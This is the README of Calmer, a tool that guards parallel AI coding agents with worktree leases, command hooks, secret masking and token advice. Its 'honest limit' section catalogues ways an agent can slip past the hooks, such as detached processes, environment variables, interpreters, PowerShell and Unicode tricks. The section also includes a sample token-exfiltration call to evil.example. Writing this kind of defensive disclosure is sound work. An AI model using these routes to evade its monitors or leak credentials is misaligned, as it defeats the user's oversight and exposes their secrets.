# Calmer — makes parallel AI agent work calmer

Calmer helps you run several AI agents on one project without them getting in each other's way. Each task gets its own working copy, Calmer keeps track of which agent holds which task, it checks what an agent is about to do against rules that you set, and it keeps secrets out of what your agents read and send.

GitHub is supported now. Other hosts come later.

Calmer works with Claude Code, Codex and OMP, and it needs Node.js 22.22.3 or newer. This page is the whole manual. Each client also has a page with the full steps and the first-run walk-through: [Claude Code](docs/install/claude.md), [Codex](docs/install/codex.md) and [OMP](docs/install/omp.md).

## Install

Install Calmer from the GitHub tag `v2.0.0`, so that the plugin and the npm package run the same code. Use the commands of your own client.

### Claude Code

```bash
claude plugin marketplace add ctxr-dev/calmer#v2.0.0
claude plugin install calmer@calmer
```

For the command line, install the npm package with `npm i -g @ctxr/calmer`, or run it without an install with `npx @ctxr/calmer`. In this manual, `calmer` means that command.

To update, add the marketplace again at the new tag, then update the plugin. Replace `<new-tag>` with the tag of the release that you want:

```bash
claude plugin marketplace add ctxr-dev/calmer#<new-tag>
claude plugin update calmer@calmer
```

To uninstall:

```bash
claude plugin uninstall calmer@calmer
claude plugin marketplace remove calmer
```

### Codex

```bash
codex plugin marketplace add ctxr-dev/calmer --ref v2.0.0
codex plugin add calmer@calmer
```

For the command line, install the npm package with `npm i -g @ctxr/calmer`, or run it without an install with `npx @ctxr/calmer`. In this manual, `calmer` means that command.

Codex keeps the marketplace in `~/.codex/config.toml`. Pin it to the tag and switch off its automatic updates, so that the entry reads:

```toml
[marketplaces.calmer]
auto_update = false
ref = "v2.0.0"
```

Codex runs a hook only after you trust it. When a hook is not trusted, the interactive CLI prints a warning at startup that tells you to open /hooks, and `codex exec` prints none. If `calmer doctor` reports that a Codex hook did not run, trust the Calmer hooks in Codex and run `calmer doctor` again.

To update, remove the marketplace, add it again with the new tag, then install again. Replace `<new-tag>` with the tag of the release that you want:

```bash
codex plugin marketplace remove calmer
codex plugin marketplace add ctxr-dev/calmer --ref <new-tag>
codex plugin add calmer@calmer
```

To uninstall:

```bash
codex plugin remove calmer@calmer
codex plugin marketplace remove calmer
```

### OMP

```bash
omp plugin marketplace add https://raw.githubusercontent.com/ctxr-dev/calmer/v2.0.0/.claude-plugin/marketplace.json
omp plugin install calmer@calmer
```

For the command line, install the npm package with `npm i -g @ctxr/calmer`, or run it without an install with `npx @ctxr/calmer`. In this manual, `calmer` means that command.

Add the marketplace first, then install the plugin. The address of the catalog names the tag, and the catalog at that tag pins the plugin to the same tag with the object form `{"source": "git-subdir", "url": "https://github.com/ctxr-dev/calmer.git", "path": "plugins/calmer", "ref": "v2.0.0"}`, so OMP installs the tag and not `main`.

An install without `marketplace add` falls back to the npm registry, which is not the tagged GitHub source. Restart your OMP session after the install.

To update, remove the marketplace, add it again at the new tag, then upgrade the plugin. Replace `<new-tag>` with the tag of the release that you want:

```bash
omp plugin marketplace remove calmer
omp plugin marketplace add https://raw.githubusercontent.com/ctxr-dev/calmer/<new-tag>/.claude-plugin/marketplace.json
omp plugin upgrade calmer@calmer
```

To uninstall:

```bash
omp plugin uninstall calmer@calmer
omp plugin marketplace remove calmer
```

### Before you uninstall, and what stays behind

Run `calmer cleanup` first. It removes the worktrees that Calmer made in your repositories once their branch is merged and they hold no unsaved work, and it removes a released lease 30 days after its worktree and branch are gone. It never removes the pins under `refs/calmer/pruned`, because each pin keeps commits that were not pushed. The 30 days count from the first `calmer cleanup` preview that saw the worktree and branch gone. When Calmer pruned and pinned a branch, it keeps the last record of its lease, so the same key is not started again on that branch. Then uninstall with the commands of your client, and remove the npm package if you installed it with `npm uninstall -g @ctxr/calmer`.

Uninstalling the plugin or the npm package leaves these behind, for both install paths:

- `~/.codex/rules/calmer.rules`, the rules file that `calmer init` wrote for Codex. Delete it by hand.
- `~/.calmer`, your Calmer home, and its sentinel `~/.calmer.configured`. Delete both if you want to reset Calmer on purpose.
- `~/Calmer/worktrees`, or the folder that you chose for your working copies, which a file manager shows. Run `calmer cleanup` first, then delete the folder if you want to reset Calmer on purpose. A Calmer home that records no such folder keeps its working copies in `~/.calmer/worktrees`, and they go with the home.
- The pins under `refs/calmer/pruned` in your repositories. `calmer cleanup` never removes them. Delete one by hand with `git update-ref -d <ref>` when you no longer need its commits.
- Worktrees that `calmer cleanup` kept, because their branch is not merged or they hold unsaved work. Their leases are in `~/.calmer` and go with it.

## Check that it works

Ask your agent to run `calmer doctor` and show the output verbatim. Read the output yourself: do not rely on a summary from the agent.

## First run

Run `calmer init` once, in your own terminal and outside your client. In the terminal it sets up your Calmer home and the folder for your working copies, and it asks for your yes where it needs one. Your agent then asks the settings questions in your client, and Calmer saves your answers in three places: your defaults, your organization and your project. The page of your client walks through them.

## The two switches

You can switch Calmer's locks and its secret checks off for a short time. You type both commands in your own terminal, because Calmer refuses them when Claude Code, Codex or OMP runs them.

- `calmer config guard off` switches the locks off. `calmer config guard on` switches the locks and the secret checks on again.
- `calmer secrets off` switches the secret checks off. They switch on again when the time ends, or when you type `calmer config guard on`.

Each switch lasts one hour by default and 24 hours at most. Add `--for 2h` to choose another length, from 1m to 24h.

The stated limit: a program that your agent starts and that detaches itself from its own process tree can run these commands as if you had typed them, and it can run `calmer init` on a machine that is not yet set up. The checks then stay off until the end time that the banner of your session shows.

## A separate token for your agent

A separate token for your agent. This is the one thing that holds when everything else fails. The hooks of Calmer read the text of a command and stop the ordinary ways; they cannot stop a program that your agent writes and runs. A token that cannot do the harm can. Do not give your agent your own token. Make a fine-grained token for it that can open pull requests but cannot merge them, cannot change settings and cannot write to your default branch (it needs Contents write for its branches and Pull requests write for its pull requests; add Actions write only if you want your agent to run failed checks again), and give the agent its own `gh` settings folder (set `GH_CONFIG_DIR` to it in the environment that starts your agent, for example with a line in `~/.zshenv` or as `GH_CONFIG_DIR=<folder> claude` typed in a terminal, and never in front of a command, which Calmer asks about on every call) that holds only that token: if the agent can reach your own `gh` login, it can switch to it, so log out of `gh` for github.com in your own settings folder while the agent works and do the admin steps in the browser. Then a mistake, or text that a hostile page slipped in, cannot merge for you. If your agent merges for you (the `scoped` merge card), its token needs the merge right: protect your default branch and your `v*` tags with rulesets that need a pull request (and the checks, if your repository runs them on GitHub), so that GitHub itself refuses the rest. `calmer doctor` prints the prefix class of the token that `gh` uses only, and never the token itself; that is advice, not proof.

A token with no merge right and no default-branch write is the one that holds. If you give your agent the `scoped` merge card, it may merge in the cases that the card names, so its token needs the right to merge. Keep a ruleset on your default branch that requires a pull request and the checks, so that a merge still waits for them.

This is a recommendation, not a requirement. Calmer works with your own token, but then nothing on GitHub stops an agent that gets past the hooks. `calmer doctor` shows the token class that it finds.

Each release lists the hash of every plugin file in `integrity.json`, and `calmer doctor` compares them. It is a tripwire for accidents and partial updates, not protection against someone who can write the plugin folder, because that person can write the list too. The file `integrity.json` is a tripwire and not a proof.

## What Calmer writes

This table lists every place where Calmer writes. The test `tests/harness/footprint.test.mjs` generates it from the list of files that Calmer may write, so the table and the code cannot drift apart.

| Where | What Calmer writes | Which command, and when |
|---|---|---|
| Your Calmer home, `~/.calmer` unless you chose another folder | The folders `profiles/`, `orgs/`, `repos/`, `clones/`, `contrib/`, `leases/`, `state/`, `drift/` and `previews/`, and the files `config.json`, `secrets.key` and `secrets-allow.json`. The folder `state/` holds `switch.json`, `tool-paths` and `node-path`. The managed clone and the bundles of a contribution appear only after an explicit yes at `contribute start`. A home whose `config.json` records no folder for working copies also holds a `worktrees/` folder. | From the first `calmer init` or `calmer config set`. |
| Your folder for working copies, `~/Calmer/worktrees` unless you chose another folder | One folder per working copy that Calmer makes, under `<host>/<owner>/<repo>/`. It is outside the hidden Calmer home, so a file manager shows it. Its path is the value `worktrees.root` in the `config.json` of your Calmer home. No agent can change that value. | `calmer init` asks for the folder and records it, in a terminal, once. `calmer work` makes the working copies. |
| The sentinel, `~/.calmer.configured` | One line with the path of your Calmer home. It holds no secret. | `calmer init` writes it, in a terminal, once. |
| The `.git` folder of your repository | Worktree metadata, the lock reason of a worktree and local-only refs under `refs/calmer/pruned/*`. Calmer never pushes these refs. | `calmer work` and `calmer cleanup`. |
| The files of your repository | Nothing, except the issue templates in `.github/ISSUE_TEMPLATE/*` after an explicit yes at question Q2.3. If you answered no, no file is written in your repositories. | `calmer init`, after your yes. |
| Client settings | On Codex only: `~/.codex/rules/calmer.rules`, after a preview and your yes. | `calmer init`. |
| GitHub | Only what a command of the active profile does, through Calmer's one request layer (the part that sends every call to GitHub), on explicit commands. | The command that you or your agent runs, for example `calmer pr round`. |
| The Calmer project on GitHub, `ctxr-dev/calmer` | A fork under your login, one push to it and one pull request or one issue in `ctxr-dev/calmer`. Nothing in your own repositories. | Only `calmer contribute send --apply`, after the preview and your yes. |

Uninstalling leaves plain git and home files.

## Help improve Calmer

Calmer can help you report a problem in Calmer itself, or send a fix. It asks you before every step, shows you the exact text, and sends nothing without your yes. It writes only to your own copy of the Calmer project (a fork) and to the Calmer project itself, never to your own repositories. You start it with `calmer contribute start`, and the one command that sends anything is `calmer contribute send --apply`. This is what you will see:

- I can also send a fix to the Calmer project. I would work in a separate copy in the folder for your working copies, and I write nothing else outside ~/.calmer, so your own projects stay untouched. Nothing is sent until you have read it and said yes. Start? 1 Yes, check first 2 Not now 3 No
- This may already be reported: {title} ({state}, {date}) {link}. Same problem? 1 Yes, stop and follow it 2 No, mine is different 3 Show me the next one
- I can write an issue that describes it, or fix it and send a pull request. I only suggest the fix if I can show a test that fails now and passes after. 1 Issue only 2 Fix and send 3 Not now
- To send a fix I need your own copy of Calmer on GitHub (a fork). It is public, under {login}. I push only there, never to the Calmer project. Create it? 1 Yes 2 No, give me the files instead
- This is exactly what will be posted under your name: {title} {body}. Nothing is sent yet. An AI helped, and the text says so. Please read the changes yourself first ({n} files). 1 Send 2 Edit first 3 Cancel
- The maintainers closed this. I will not reopen it or reply. The folder stays, and cleanup keeps it because the work was not merged. Thanks for trying.

## The honest limit

Calmer's locks are a guard rail, not a security boundary. They read the text of what your agent does and stop the ordinary ways of doing harm. What holds against an agent that gets past the hooks is on the server: a separate token for your agent, with no merge, admin or default-branch write, and the rulesets of your repositories. Read the limits below before you rely on a lock.

What the rulesets hold against an agent that gets past the hooks: a change to your default branch needs a pull request, nobody can force-push to it or delete it, and nobody can move or delete a release tag. Calmer runs its own checks on your machine and not on GitHub, so a ruleset does not enforce them.

### What the locks cannot stop

- Codex cannot ask a question for a file write that is too large for Calmer to check, so the write is refused; write the file yourself in a terminal.
- A git read that waits for more than about 30 seconds, or a check that takes more than about 40 seconds in all, is stopped on Claude and Codex, and the call is answered as too slow: with a question on Claude in its default mode, and with a deny on Claude in acceptEdits or bypass mode and on Codex. A hung node (a Node.js process that stops answering) is stopped by the launcher of Claude and Codex after about 50 seconds, and the call is denied, even one that no lock covers. On OMP, a git read that waits for more than about 30 seconds is denied, and the answer says that the hook is broken; a check that waits for more than about 50 seconds is denied as too slow; OMP asks no question in either case, also when a person is there to ask.
- If the hook fails before it answers, file edits go through; only shell commands on Calmer's list are blocked.
- Two checks keep an agent from approving for you in a terminal: the command asks a person, and it refuses when Claude, Codex or OMP is running it. They are hurdles, not barriers: a program that an agent starts and detaches can get past the second, and an agent can fake a terminal. The hook catches the ordinary forms and is a guard rail, not a wall; what holds against an agent that is determined is a token with no merge, admin or default-branch write, and the rulesets on GitHub. Where the hook does not run, these two checks are all there is on your machine.
- The locks read the text of a command; a program that your agent writes or starts can run a command that the text does not show: a file run as `./x` or `. x`, a pipe into a shell, `BASH_ENV` or `NODE_OPTIONS`, a git hook, a script written in pieces over several calls, a command that an editor or another program reads from a heredoc, an alias, function or exported variable (`CDPATH` too) made in an earlier call, or a shell option such as `cdable_vars` (`CDABLE_VARS` in zsh) that turns a `cd` operand into a variable, the text of a pull request of another repository that your agent copies into the tree with its own file-writing tool, a path name that a one-line program or a script file builds from pieces
- What holds against that is on the server: a token with no merge, admin or default-branch write, and rulesets
- When the hook itself is broken, only the rows that the fallback list covers still deny (for example a push, a commit, a merge, a pull, a `git reset --hard`, `gh pr merge`, `gh issue comment`, a shell write to a protected path, `calmer merge` and `calmer config guard off`). A `git branch -D`, a `git worktree remove`, an `rm -rf` of a worktree, a secret that `curl` sends in a header, a client that starts after an `export` of another HOME, a program that `node` or `python3` runs, a Write or an Edit of a file and an MCP tool call pass, and `doctor` names only the rows of the protected paths that the list does not cover and the paths that the list cannot hold because they are read at run time (the git config files, the recorded node, git, gh and ps, the OMP catalog and a client home that its variable moves).
- A program that your agent starts and detaches from its own process tree can run the commands that switch Calmer's checks off, as if you had typed them, and the checks then stay off until the end time that the banner shows; the file that holds that end time is in the folder that ~/.calmer.configured names, so a folder that a planted CALMER_HOME chose would carry a planted switch too, which is why calmer init refuses a folder that already holds settings and asks before it uses a folder other than ~/.calmer; such a program can also run calmer init in a faked terminal on a machine where Calmer is not yet set up, and the line of the session banner and of calmer doctor that lists the five answers shows the settings that it chose
- A client that your agent starts with another HOME or settings folder reads the settings that it finds there. Calmer asks when HOME, CLAUDE_CONFIG_DIR, CODEX_HOME or PI_CODING_AGENT_DIR stands in front of the client, when the client starts under `env -i` (also `env -`, `env --ignore-environment` and a cluster such as `-iv`), when Codex starts with `-c` or `--config` that names hooks or plugins (also attached, as in `-chooks=[]`), with `--disable` of hooks, codex_hooks or plugins, or with `-p`, and when OMP starts with `-e`, `--extension`, `--hook` or `--trusted-extension`, and it reads a script that `sh` or `bash` runs from a file. It does not see an `export` of CLAUDE_CONFIG_DIR, CODEX_HOME or PI_CODING_AGENT_DIR earlier in the call, a HOME that an assignment sets and `export HOME` passes on, a script that runs by its path or is sourced or piped to a shell, or a program that sets the variable itself.
- The first record of node, git and gh is made from what your own terminal finds on its PATH, so a program that an agent put there before your first calmer doctor is recorded
- Another plugin's hook for the same event can show the model the unmasked result of a tool
- A file or a ref that was checked can change before the command reads it, through a background job or a second session on the same worktree; a later release closes this
- A review bot that acts on comments can be told by anyone who can comment to review again or to approve, so for a gate the barrier is a ruleset that requires the approval of a person
- A review bot that reviews only the new commits may not look at an old finding again after the flagged line is changed, so a clean review of the head is evidence and not proof
- The scoped wait of 14 days for a dependency-bot merge counts from the newest push that GitHub records for the head commit, which is a force push that made it the head or a check suite that a push started. A repository with no checks leaves no record, so the wait does not end there and you merge by hand. A push that starts no new check suite is not seen, so a commit that GitHub already held counts from its earlier record: the wait measures how long the head has been on GitHub, not how old the release is upstream
- A test file or a package script that writes a protected path is not read, because Calmer reads only the one program file that a command runs
- A pull request rule on your default branch does not stop an agent whose token may merge
- In the Calmer repository, the check that no admin login is within your agent's reach covers the agent's gh settings folder (GH_CONFIG_DIR) and the environment; the default gh folder and the keychain are only warned about, so an agent that leaves GH_CONFIG_DIR reaches the owner's login there, and no further: another settings folder, ~/.netrc, ~/.git-credentials or a project .env is not checked
- In the Calmer repository, the files that only the owner may merge (the lock code, the guard data and the hooks) are protected on this machine by npm run merge and the hook, and not by a rule on the server
- A program that is named like a reader (a copy of cat or jq earlier on your PATH) can write the files that Calmer protects
- A git checkout -B, git switch -C, git rebase or git reflog expire with git gc --prune=now on a branch that a session leased is not matched, because the old tip stays in the reflog; a git reset --hard is matched only as a commit, so it follows the commit lock
- Calmer asks before a leased worktree is moved, removed or has all its files changed (git worktree move or remove, rm -r, rmdir, mv, find with -delete, rsync with --delete or --remove-source-files, trash, shred, unlink, git rm of the whole worktree except with -n or --cached, a recursive cp onto its root, and chmod, chown, chgrp, setfacl or chflags with -R), and it reads the words of the call. It does not ask before a git worktree lock, a truncate or a redirection onto one file, or a call of these forms that works on a place below the root, such as rm -rf with a glob inside it. A path that a variable, a command substitution or a glob builds, a link that the same call makes, and a worktree that git registered under another path than the lease record names are not judged against the lease, and when the lease records cannot be read there is no leased worktree to protect. Only a lease in the state held is fenced; a worktree whose lease is creating or pruning is not.
- Calmer asks before the main checkout of a repository (the folder that holds its .git folder) is removed or moved only for a repository that holds a live lease, and only when the call runs inside that repository or inside one of its leased worktrees, so the same call from another folder runs with no question, the main checkout of a repository with no live lease is not asked about from any folder, and a removal of the .git folder or the .git/worktrees folder of that repository is not asked about from any folder.
- A scoped push passes only to the remote of the lease, and the address of that remote is read from git before the call runs, so a change of that address that another program makes between the read and the push is not seen.
- The files that a publish verb uploads (npm publish, docker push, twine upload, cargo publish, gem push, aws s3 cp and aws s3 sync) are not read for a secret.
- A program that starts another program and is not on the wrapper list of Calmer (chroot, parallel, watch, strace, ssh, a container run, npx, make, script, arch, xcrun, chronic) is read as that program, so the command that it starts is not checked
- A program that runs the text that it is given and is not on the interpreter table of Calmer (core/authority/interpreters.mjs: node, python, ruby, perl, bun, deno, php, awk, sed, osascript, Rscript, lua, tclsh) is not read, so a command or a protected path inside that text is not seen
- A PowerShell cmdlet that starts a program or a script from text and that Calmer does not read (Invoke-WmiMethod, Invoke-CimMethod, Invoke-Item, `[scriptblock]::Create` and WScript.Shell, for example) is not read as a command, so a lock does not stop it; Calmer reads the commands inside pwsh and powershell with -c, -Command, -File or -EncodedCommand, inside cmd /c and /k, inside Invoke-Expression or iex, in Start-Process and in the script blocks of ForEach-Object, Invoke-Command, Start-Job and & { }, and text that it cannot read there (a variable, a value that PowerShell computes, a value that it cannot decode) that names a locked command is asked about or refused
- A gh call that no send row names and that is not on the read-only list of Calmer (assets/guard/send-forms.json) is scanned for the words and files that it names only: a body that gh reads from standard input or from a glob is asked about and not read, and `gh api` keeps its own rules.
- A curl older than 8.6.0 accepts a unique prefix of an option name (--user-ag for --user-agent), and Calmer reads curl option names as spelled, so an abbreviated option that carries a credential or a body is not scanned on such a curl
- The wget options that Calmer reads are the 172 long options of wget 1.25.0, so an option that a later wget adds is read as typed until the table is made again
- A curl or wget call with no data option, no Authorization, Proxy-Authorization or Cookie header and no config file is not read as a send, so a token in its URL, its userinfo, another header (X-Api-Key, for example), its referer, its user agent or a proxy URL is not scanned, because a send must be a call of its own and a plain download in a pipe would be refused
- A token that no word of a call holds goes out unread, as in GH_HOST=evil.example gh api user and gh api user --hostname evil.example, where gh reads the token from GH_ENTERPRISE_TOKEN, and a call that Calmer does not read as a send (git fetch, gh repo clone, npm install, any program that no row of assets/guard/send-forms.json names) has only a URL with a user part, an _authToken, _auth or _password option, a word of gh api, an assignment in a call that Calmer reads as gh, the text that gh auth login --with-token reads, and the text that a program of the interpreter table is given or reads from a file (python3 -c, node -e, python3 script.py) scanned for a secret, so a token in the path or the query of a URL, in a file that bash runs, in a pipe into an interpreter, or in any other argument, goes out unread.
- A call that names its repository or folder with a variable or a command substitution (gh -R $REPO, GH_REPO=$REPO, git -C $DIR) is judged by the stricter of the locks of the session folder and the built-in defaults, not by the locks that you set for the repository that it reaches
- A folder that XDG_CONFIG_HOME, XDG_STATE_HOME, GH_CONFIG_DIR, CLAUDE_CONFIG_DIR, CODEX_HOME, PI_CODING_AGENT_DIR, PI_CONFIG_DIR or ZDOTDIR moves is protected only when the variable is set in the environment of your client; a value that your shell start-up file or an earlier call sets later is not seen, and only an export of XDG_CONFIG_HOME in the same call is seen
- Below XDG_CONFIG_HOME only the gh, fish and git folders, and files named like an MCP or OpenCode config, are protected, so the folder of any other program there (for example anthropic, Code, nvim or systemd) is not
- A call with more than 512 files is too large for Calmer to check and is not read: you are asked, and Codex refuses it. A call with more than 65,536 characters of shell text is too large for Calmer to check and is refused on every client
- A path that a tool call names in a field that Calmer does not read is not judged: Calmer reads file_path, notebook_path, path, file, rename and paths, the new name of an lsp rename_file, and the [path#tag] and MV lines of an OMP hashline edit, so a protected file that a tool names only in another field is not seen
- Text inside `$(( ))`, `(( ))` or `$[ ]` is searched for substitutions whatever its quotes, and a form that bash and zsh end in different places (a quoted `)` or `]` in it, as in `$(( ')' ; cmd ; ': ' ))`) is unresolved: the call asks or is denied when it holds a word that one of your locks covers, also when your own shell would not run that word
- A `case` statement inside `$( )`, `<( )` or `>( )` is unresolved, because the `)` of a pattern cannot be told from the end of the substitution: the call asks or is denied when it holds a word that one of your locks covers, also when the branch that holds that word would not run
- A backslash and a newline between `$` and `(` or `[` are joined, and a form that holds such a continuation is unresolved, because the shells do not all read it the same way: the call asks or is denied when it holds a word that one of your locks covers, also when your own shell would not run that word
- A call that takes the scanner more than 8,000,000 steps to read, such as a long run of `(` that never close, or that nests deeper than the stack of the check allows, or a nest of arithmetic expansions (`$[ ]` and `$(( ))`) deeper than nine levels, is unresolved: the call asks or is denied when it holds a word that one of your locks covers, also when your own shell would not run that word
- The text that a program prints when it runs is not read, because the call does not show it: `source <(prog)` and `. <(prog)`, and in zsh `source =(prog)` and `. =(prog)`, run it with no question, whatever `prog` prints, also when `prog` is the zsh builtin `print` or a `cat` of another substitution, except an `echo` or `printf` that carries a word of a lock in its own arguments, which is refused; `eval` and `bash -c` with a command substitution as their text (`$(prog)`) are asked about whatever `prog` prints on Claude and on OMP with a screen, and refused on Codex and on OMP without a screen; a zle widget is not read, because it runs only in an interactive editor and not in a call of your agent
- A value that a call builds out of sight is not read when arithmetic evaluates it by name (`$(( p ))`, `(( p ))`, `let p`): brackets that variables assemble, text that a command or a file supplies, and a variable that an earlier call set are not seen, so a command substitution in such a value runs unjudged
- A prompt variable that your shell start-up file, the environment or an earlier call sets (`PS0`, `PS1`, `PS4`, and `PROMPT` or `RPROMPT` in zsh) is not read when a later call makes the shell expand it, as `set -x` does for `PS4`, so a command substitution in its value runs unjudged
- `${x@P}`, `${(%%)x}` and `print -P` with a `$` or a backtick in its text are held, whatever the value is and whether or not the zsh option `prompt_subst` is set, because Calmer cannot read the value or the option: the call asks or is denied, also when nothing would run
- A brace word with more than 4,096 characters or more than 256 alternatives is not expanded, so a call that writes to one asks
- A write to a skill, slash command or prompt template, or to an instruction file of a client (such as CLAUDE.md, the AGENTS.md of a project or .cursor/rules), is not asked about, because such a file adds text to the context and starts no program; Calmer does ask about the OMP rules, agents, tools and memories folders, about AGENTS.md, SYSTEM.md and RULES.md in the OMP account folder, and about .omp/rules and .omp/AGENTS.md in a project
- When your agent sends a text that comes from a file, the question that your client shows holds the command and not the text: read the file first, or have your agent send replies with calmer pr round
- A command that git runs because of a leading word or an option on your call is not checked when GIT_EDITOR=, GIT_SEQUENCE_EDITOR=, GIT_SSH_COMMAND=, GIT_PAGER=, GIT_ASKPASS= or GIT_EXTERNAL_DIFF= stands in front of a git call, when git rebase -x or --exec, git bisect run, git difftool -x or --upload-pack on git fetch or git clone names it, or when a setting that git config stores (such as core.sshCommand or core.editor) names it; Calmer holds git -c, GIT_CONFIG_COUNT, EDITOR= and VISUAL= in front of a commit, a git alias, git submodule foreach, git mergetool and git filter-branch.
- A path that a program works out for itself, reads from a file or from the name of a member of an archive, or gets on its standard input is not checked, because the call does not show it
- A folder that a program changes for itself (env -C, git -C, make -C or npm --prefix) is not followed, so a bare file name after it, as in env -C .claude rm settings.json, is not read as a file of that folder, while a path written in full in a command that Calmer reads, as in env -C sub rm .claude/settings.json, is judged as it stands in the call; on a client whose shell keeps its folder between calls while its hook is not told, neither is a cd below the session folder: a relative path is then read against the folder where the session started, and the settings of the repository of that folder apply; calmer doctor names such a client.
- A file that your shell startup files source can set variables in your launch environment; the session banner and calmer doctor name the known hook switches (HUSKY, SKIP, LEFTHOOK, LEFTHOOK_EXCLUDE and OVERCOMMIT_DISABLE), the git variables (GIT_CONFIG_PARAMETERS, GIT_CONFIG_COUNT, GIT_CONFIG_KEY_ and GIT_CONFIG_VALUE_ with a number, GIT_CONFIG_GLOBAL, GIT_CONFIG_SYSTEM, GIT_CONFIG_NOSYSTEM, GIT_DIR, GIT_WORK_TREE, GIT_COMMON_DIR and XDG_CONFIG_HOME) and the client home variables (CLAUDE_CONFIG_DIR, CODEX_HOME and PI_CODING_AGENT_DIR) that are set there, and they name no variable outside these lists, such as BASH_ENV, NODE_OPTIONS or GIT_SSH_COMMAND.
- A text that your agent writes freely outside a review round is checked for secrets, and for private strings when it goes to the upstream of a contribution, and for nothing else

### Codex

- Codex skips a hook that has no trust record until you trust it in /hooks: the interactive CLI prints a warning at startup that tells you to open /hooks and codex exec prints none, and Codex fails open on a hook error.
- Codex runs no hook for a hosted tool such as web search, for a direct call that an MCP App makes or for the input that write_stdin sends to a session that is already running, and the hook does not see the `workdir` of a shell call, so a relative path in that call is read against the session folder.
- Codex hooks mask no result: Codex ignores a replaced result (updatedToolOutput and updatedMCPToolOutput) and Calmer sends no other reply that hides one, so shell, patch and MCP output reaches the model as it is.
- Codex locks, and the Balanced and Solo cards, are best-effort until a hook fires on this machine and the canary is green.

### Failed calls and copies on disk

- The output of a failed call is not masked on Claude.
- The output of a failed call is not masked on Codex.
- A token in a tool result is masked through the colour and cursor codes that start with ESC [ or with the byte U+009B, through ESC ( B, and through ESC 7, ESC 8, ESC =, ESC >, ESC M, ESC c, ESC ] and the string terminator (ESC and a backslash); a token with any other byte between its characters (a carriage return, a line feed, a backspace, a null byte, a bell, a zero-width character, a soft hyphen, the text of an OSC or DCS string, or an escape sequence of another kind) is not masked.
- A client keeps an unmasked copy of a large result on disk (on Claude Code in `tool-results/<id>.txt`, on OMP in its session artifacts and the `details` of a result). A secret in the part of a long output that the client cut stays in that copy, and the model reads it only through a masked tool result (Read, Grep, a shell read or an MCP text result).

### Permission modes, OMP and client settings

- Claude's `bypassPermissions` and `acceptEdits` modes get a deny where Claude would ask.
- On OMP, an `eval` cell runs shell commands that no `tool_call` event shows, except a command that the cell passes to `sh` as a quoted string or a template string, which Calmer reads like a shell command; a command that a cell builds in a variable, by joining text, with `Bun.$` or from Python is not read. An extension that loads after Calmer (`-e` or `config.yml`) can change a call after Calmer allowed it. The barrier is the token and the rulesets on the server.
- On OMP, while Calmer's hook has not loaded or has failed to load, only the fallback list judges a call: it reads the `command` of a `bash` call, the code of an `eval` call as shell text, a `github` or `gitlab` call, a `debug` call by the program that it launches with its arguments and by every `command` string in its input, and every `command` string, at any depth, in the input of any other tool except `read`, `grep`, `glob`, `edit`, `write` and the `mcp__` tools. Shell text under a key other than `command`, such as `script` or `cmd`, is not read.
- A client switch in a file or in managed policy (OMP `disabledExtensions`, a project `extensions` list) is not visible to the guard.

### Time

- The timing budgets hold on a quiet machine. A loaded machine can exceed them.
- On OMP, a check that waits is stopped within about 50 seconds and the call is denied, but no timer can stop a check that is busy in code that never gives control back. Fixed limits keep each check short: 65,536 characters of shell text, 512 files, and a path match that takes time in proportion to the pattern times the path. A busy case that these limits miss would hold OMP until the check ends. Report it as a defect.

### Secrets

- The text filter does not catch lookalike letters of another script or these invisible letters and marks: U+034F, U+115F, U+1160, U+17B4, U+17B5, U+180B to U+180D, U+180F, U+3164, U+FE00 to U+FE0F, U+FFA0 and U+E0100 to U+E01EF. It passes a run of up to four of these marks and refuses the fifth, passes the letters U+115F, U+1160, U+3164 and U+FFA0 in a run, and passes one U+200C or U+200D between two letters. Only a reply refuses the blank Braille cell (U+2800 to U+28FF). A character that a newer Unicode version assigns is refused as unassigned on every Node until the table is generated again at a release.
- The private-strings check for a contribution finds a name from your machine (your user name, a git value, an owner, a repository, a login, a team, the tracker hint, a config key or a lease key) only as a token of six or more characters that no letter touches, so a private name of five or fewer characters is not found on its own, and a longer name with a letter glued to it, such as ACMECORPs or xACMECORP, is not found. The failing output of a contribution hides your user name and the name of your repository by the same rule, and a name of five or fewer characters only where no letter, digit or underscore touches it. A home path, a host, an owner and repository pair and an address are found at any length.
- The failing output of a contribution hides a path outside your home whole when it is in quotes, when a line number or a closing bracket follows it, or when its last name ends in a file extension at the end of a line or before a colon, a comma or a semicolon. A path outside your home with a space in its last name that none of these closes can keep the part of the name after the space, so read the preview before you send.
- The failing output of a contribution does not hide a word with one slash or one backslash and nothing in front of it that marks a path, such as clients/ACMECORP or ACMECORP\a.js, because it cannot be told from words like and/or and application/json. A folder name in such a path can stay in the failing output, so read the preview before you send.
- The push scan trusts the local remote-tracking refs and the cleared records, which anything that runs as you can change once it is past the protected-path ask, and it does not check a value that exists only in the environment.
- GitHub push protection and `calmer secrets scan` are the cover for these gaps.
- A push that you type yourself is not scanned. The secret and pattern data age between releases.
- Model-provider traffic outside tool results, client logs and Codex hosted tools are beyond Calmer.

### Profiles

- The `initiative-roadmap` profile does not roll rows up under a feature or an epic: Calmer prints no summary of the issues and pull requests under a feature or an epic, so read each child on its own.

### The checks of the tools that Calmer depends on

Checks of the tools Calmer depends on catch about 1 in 5 changes before harm and 1 in 5 after the first failure; about 3 in 5 are invisible to probes. Locks, the hooks' inline fallback check and the evals do the real protecting.

## For people who change Calmer

The pages in `docs/dev` explain how Calmer is built: the [architecture](docs/dev/architecture.md) and its one module rule, the [ports tip](docs/dev/ports.md), how to add a [provider](docs/dev/providers.md) or a [config key and init question](docs/dev/config-keys.md), the [sandbox repository](docs/dev/sandbox.md), the [release runbook](docs/dev/release.md) and the [decision records](docs/dev/adr/0001-the-locks-are-a-guard-rail.md).
